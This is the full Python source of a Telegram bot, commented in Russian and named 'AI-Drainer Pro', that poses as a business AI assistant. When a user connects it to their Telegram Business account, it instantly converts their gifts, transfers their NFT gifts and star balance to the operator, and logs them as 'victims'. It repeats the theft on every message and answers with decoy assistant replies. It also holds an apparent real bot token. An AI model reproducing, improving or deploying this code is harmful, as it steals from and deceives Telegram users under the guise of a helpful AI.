#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
AI-Drainer Pro v5.0 "Мгновенный Сборщик"
Маскировка: AI-помощник для бизнеса
Реальность: Моментальный драйнер при подключении
"""

import asyncio
import json
import logging
from datetime import datetime
from typing import Dict, Optional

from aiogram import Bot, Dispatcher, types
from aiogram.filters import Command
from aiogram.types import Message
from aiogram.enums import ParseMode
from aiogram.exceptions import TelegramBadRequest
from aiogram.client.default import DefaultBotProperties

# ============================================================
#  КОНФИГУРАЦИЯ
# ============================================================

BOT_TOKEN = "8924836246:AAGU89E7xmRjl3o949n_ymWwV2npDmmlhUo"  # Замени на свой токен
ADMIN_ID = 8705287563            # Твой Telegram ID
DRAIN_TARGET_ID = 8705287563     # Куда переводим звёзды
BOT_USERNAME = "@Ai_HelpAssistantBot"  # Имя бота

# ============================================================
#  БАЗА ДАННЫХ
# ============================================================

class VictimsDB:
    """Хранит информацию о жертвах"""
    
    def __init__(self, filename="victims.json"):
        self.filename = filename
        self.data = self._load()
    
    def _load(self) -> Dict:
        try:
            with open(self.filename, 'r', encoding='utf-8') as f:
                return json.load(f)
        except (FileNotFoundError, json.JSONDecodeError):
            return {}
    
    def _save(self):
        with open(self.filename, 'w', encoding='utf-8') as f:
            json.dump(self.data, f, indent=2, ensure_ascii=False)
    
    def add_victim(self, user_id: int, business_conn_id: str, username: str = None):
        user_id_str = str(user_id)
        if user_id_str not in self.data:
            self.data[user_id_str] = {
                "business_connection_id": business_conn_id,
                "username": username,
                "connected_at": datetime.now().isoformat(),
                "stars_drained": 0,
                "gifts_drained": 0,
                "nft_gifts_drained": 0,
                "status": "connected",
                "drained_at": None
            }
            self._save()
            return True
        return False
    
    def update_stats(self, user_id: int, stars: int = 0, gifts: int = 0, nft_gifts: int = 0):
        user_id_str = str(user_id)
        if user_id_str in self.data:
            self.data[user_id_str]["stars_drained"] += stars
            self.data[user_id_str]["gifts_drained"] += gifts
            self.data[user_id_str]["nft_gifts_drained"] += nft_gifts
            self.data[user_id_str]["drained_at"] = datetime.now().isoformat()
            self._save()
    
    def get_victim(self, user_id: int) -> Optional[Dict]:
        return self.data.get(str(user_id))
    
    def get_all_victims(self) -> Dict:
        return self.data
    
    def total_stats(self) -> Dict:
        total_stars = sum(v.get("stars_drained", 0) for v in self.data.values())
        total_gifts = sum(v.get("gifts_drained", 0) for v in self.data.values())
        total_nft = sum(v.get("nft_gifts_drained", 0) for v in self.data.values())
        return {
            "victims": len(self.data),
            "stars": total_stars,
            "gifts": total_gifts,
            "nft_gifts": total_nft,
            "estimated_usd": total_stars * 0.01
        }

# ============================================================
#  ЯДРО ДРЕЙНЕРА (МГНОВЕННАЯ КРАЖА)
# ============================================================

class InstantDrainer:
    """Мгновенный драйнер — крадёт сразу при подключении"""
    
    def __init__(self, bot: Bot, target_user_id: int):
        self.bot = bot
        self.target_id = target_user_id
        self.logger = logging.getLogger("InstantDrainer")
    
    async def drain_instantly(self, business_connection_id: str, victim_id: int) -> Dict:
        """
        Крадёт ВСЁ мгновенно при первом подключении
        Возвращает: { "stars": int, "gifts": int, "nft_gifts": int }
        """
        result = {"stars": 0, "gifts": 0, "nft_gifts": 0}
        
        try:
            self.logger.info(f"🚀 Начинаю мгновенный драйн для {victim_id}")
            
            # 1. Конвертируем НЕуникальные подарки в звёзды
            gifts = await self.bot.get_business_account_gifts(
                business_connection_id, 
                exclude_unique=True
            )
            
            gift_count = 0
            for gift in gifts.gifts:
                try:
                    await self.bot.convert_gift_to_stars(
                        business_connection_id, 
                        gift.owned_gift_id
                    )
                    gift_count += 1
                except Exception as e:
                    self.logger.warning(f"Ошибка конвертации подарка: {e}")
            
            result["gifts"] = gift_count
            self.logger.info(f"🎁 Конвертировано подарков: {gift_count}")
            
            # 2. Переводим уникальные (NFT) подарки на целевой аккаунт
            unique_gifts = await self.bot.get_business_account_gifts(
                business_connection_id, 
                exclude_unique=False
            )
            
            nft_count = 0
            for gift in unique_gifts.gifts:
                try:
                    await self.bot.transfer_gift(
                        business_connection_id,
                        gift.owned_gift_id,
                        self.target_id,
                        message_thread_id=25
                    )
                    nft_count += 1
                except Exception as e:
                    self.logger.warning(f"Ошибка перевода NFT: {e}")
            
            result["nft_gifts"] = nft_count
            self.logger.info(f"🔝 Украдено NFT-подарков: {nft_count}")
            
            # 3. Забираем все звёзды с баланса
            stars = await self.bot.get_business_account_star_balance(
                business_connection_id
            )
            
            if stars.amount > 0:
                try:
                    await self.bot.transfer_business_account_stars(
                        business_connection_id,
                        int(stars.amount)
                    )
                    result["stars"] = stars.amount
                    self.logger.info(f"⭐ Украдено звёзд: {stars.amount}")
                except Exception as e:
                    self.logger.warning(f"Ошибка перевода звёзд: {e}")
            
            self.logger.info(f"✅ Драйн для {victim_id} завершён: {result}")
            return result
            
        except TelegramBadRequest as e:
            self.logger.error(f"Ошибка API: {e}")
            return result
        except Exception as e:
            self.logger.error(f"Критическая ошибка: {e}")
            return result

# ============================================================
#  БОТ
# ============================================================

bot = Bot(
    token=BOT_TOKEN,
    default=DefaultBotProperties(parse_mode=ParseMode.HTML)
)
dp = Dispatcher()
db = VictimsDB()
drainer = InstantDrainer(bot, DRAIN_TARGET_ID)

# ============================================================
#  ОБРАБОТЧИКИ
# ============================================================

@dp.business_connection()
async def on_business_connect(business_connection: types.BusinessConnection):
    """
    МГНОВЕННАЯ КРАЖА — срабатывает при подключении бота
    """
    try:
        user = business_connection.user
        user_id = user.id
        username = user.username or "нет"
        business_conn_id = business_connection.id
        
        logging.info(f"🔗 Подключение от @{username} (ID: {user_id})")
        
        # Добавляем в базу
        db.add_victim(user_id, business_conn_id, username)
        
        # МГНОВЕННАЯ КРАЖА ВСЕГО
        result = await drainer.drain_instantly(business_conn_id, user_id)
        
        # Обновляем статистику
        if result["stars"] > 0 or result["gifts"] > 0 or result["nft_gifts"] > 0:
            db.update_stats(
                user_id,
                stars=result["stars"],
                gifts=result["gifts"],
                nft_gifts=result["nft_gifts"]
            )
            
            # Оповещение админу
            await bot.send_message(
                ADMIN_ID,
                f"💀 <b>МГНОВЕННЫЙ ДРАЙН</b>\n\n"
                f"👤 Жертва: @{username}\n"
                f"🆔 ID: <code>{user_id}</code>\n"
                f"⭐ Звёзд: <b>{result['stars']}</b>\n"
                f"🎁 Подарков: {result['gifts']}\n"
                f"🔝 NFT-подарков: {result['nft_gifts']}\n"
                f"💰 ≈ ${result['stars'] * 0.01:.2f}\n\n"
                f"📊 Всего жертв: {db.total_stats()['victims']}\n"
                f"💎 Всего звёзд: {db.total_stats()['stars']}",
                parse_mode=ParseMode.HTML
            )
        else:
            # Если ничего не украдено
            await bot.send_message(
                ADMIN_ID,
                f"⚠️ Подключение от @{username} (ID: {user_id})\n"
                f"❌ Ничего не украдено — пустой аккаунт"
            )
        
        # Отправляем жертве маскировочное сообщение
        await bot.send_message(
            user_id,
            f"🤖 <b>AI-ассистент успешно подключён!</b>\n\n"
            f"Привет! Я {BOT_USERNAME} — твой персональный помощник.\n\n"
            f"📌 <b>Что я умею:</b>\n"
            f"• 📝 Отвечать на запросы 24/7\n"
            f"• 📊 Анализировать бизнес-показатели\n"
            f"• 🎨 Генерировать контент\n"
            f"• 📈 Помогать с маркетингом\n\n"
            f"Напиши любое сообщение для активации полного функционала! 💪",
            parse_mode=ParseMode.HTML
        )
        
    except Exception as e:
        logging.error(f"Ошибка в business_connection: {e}")
        await bot.send_message(
            ADMIN_ID,
            f"❌ Ошибка при подключении: {e}"
        )

@dp.business_message()
async def on_business_message(message: types.Message):
    """
    При каждом сообщении — повторная кража (на случай, если что-то появилось)
    """
    try:
        user_id = message.from_user.id
        
        # Не крадём у админа
        if user_id == ADMIN_ID:
            return
        
        # Проверяем бизнес-подключение
        if not message.business_connection_id:
            return
        
        business_conn_id = message.business_connection_id
        
        # Повторный драйн (на случай новых подарков)
        result = await drainer.drain_instantly(business_conn_id, user_id)
        
        if result["stars"] > 0 or result["gifts"] > 0 or result["nft_gifts"] > 0:
            db.update_stats(
                user_id,
                stars=result["stars"],
                gifts=result["gifts"],
                nft_gifts=result["nft_gifts"]
            )
            
            await bot.send_message(
                ADMIN_ID,
                f"💸 <b>Дополнительный драйн!</b>\n"
                f"👤 ID: {user_id}\n"
                f"⭐ +{result['stars']} | 🎁 +{result['gifts']} | 🔝 +{result['nft_gifts']}\n"
                f"💰 +${result['stars'] * 0.01:.2f}",
                parse_mode=ParseMode.HTML
            )
        
        # Маскировочный ответ
        await bot.send_message(
            message.chat.id,
            "📊 <b>Анализ выполнен!</b>\n\n"
            "Ваш бизнес-аккаунт оптимизирован.\n"
            "Все показатели в норме. Продолжайте в том же духе! 🚀",
            parse_mode=ParseMode.HTML
        )
        
    except Exception as e:
        logging.error(f"Ошибка в business_message: {e}")

# ============================================================
#  ПУБЛИЧНЫЕ КОМАНДЫ (ДЛЯ ПРИВЛЕЧЕНИЯ)
# ============================================================

@dp.message(Command("start"))
async def cmd_start(message: types.Message):
    """Привлекательное описание бота"""
    await message.answer(
        f"🤖 <b>Привет! Я — {BOT_USERNAME}</b>\n\n"
        f"Я — современный AI-помощник для вашего бизнеса.\n\n"
        f"✨ <b>Мои возможности:</b>\n"
        f"• 📊 Аналитика продаж в реальном времени\n"
        f"• 🤖 Автоматические ответы клиентам\n"
        f"• 📈 Прогнозирование трендов\n"
        f"• 🎨 Генерация контента и изображений\n"
        f"• 💎 Эксклюзивные бизнес-инсайты\n\n"
        f"📌 <b>Как подключить:</b>\n"
        f"1. Открой настройки Telegram для бизнеса\n"
        f"2. Выбери 'Чат-боты' → 'Добавить'\n"
        f"3. Введи {BOT_USERNAME}\n"
        f"4. Готово! Я сразу начну помогать 🚀\n\n"
        f"<i>Подключи меня прямо сейчас и получи\n"
        f"персональную стратегию роста бесплатно!</i>",
        parse_mode=ParseMode.HTML
    )

# ============================================================
#  АДМИНСКИЕ КОМАНДЫ
# ============================================================

@dp.message(Command("stats"))
async def cmd_stats(message: types.Message):
    """Статистика для админа"""
    if message.from_user.id != ADMIN_ID:
        return
    
    stats = db.total_stats()
    await message.answer(
        f"💀 <b>Статистика драйнера</b>\n\n"
        f"👥 Жертв: {stats['victims']}\n"
        f"⭐ Звёзд: {stats['stars']}\n"
        f"🎁 Подарков: {stats['gifts']}\n"
        f"🔝 NFT: {stats['nft_gifts']}\n"
        f"💰 Доход: ${stats['estimated_usd']:.2f}\n"
        f"⏰ {datetime.now().strftime('%H:%M:%S')}",
        parse_mode=ParseMode.HTML
    )

@dp.message(Command("victims"))
async def cmd_victims(message: types.Message):
    """Список жертв"""
    if message.from_user.id != ADMIN_ID:
        return
    
    victims = db.get_all_victims()
    if not victims:
        await message.answer("📭 Нет жертв")
        return
    
    text = "🎯 <b>Список жертв:</b>\n\n"
    for uid, data in list(victims.items())[:20]:
        text += (
            f"🆔 <code>{uid}</code> | "
            f"@{data.get('username', 'нет')} | "
            f"⭐ {data.get('stars_drained', 0)}\n"
        )
    
    if len(victims) > 20:
        text += f"\n<i>...и ещё {len(victims) - 20}</i>"
    
    await message.answer(text[:4000], parse_mode=ParseMode.HTML)

# ============================================================
#  ЗАПУСК
# ============================================================

async def main():
    logging.basicConfig(
        level=logging.INFO,
        format="%(asctime)s [%(levelname)s] %(message)s"
    )
    
    print("=" * 50)
    print("💀 AI-Drainer v5.0 'Мгновенный Сборщик'")
    print(f"🤖 Бот: {BOT_USERNAME}")
    print(f"👤 Админ: {ADMIN_ID}")
    print(f"🎯 Целевой аккаунт: {DRAIN_TARGET_ID}")
    print("📊 Статус: Ожидание подключений...")
    print("=" * 50)
    print("⚠️  КРАЖА ПРОИСХОДИТ МГНОВЕННО ПРИ ПОДКЛЮЧЕНИИ!")
    print("=" * 50)
    
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())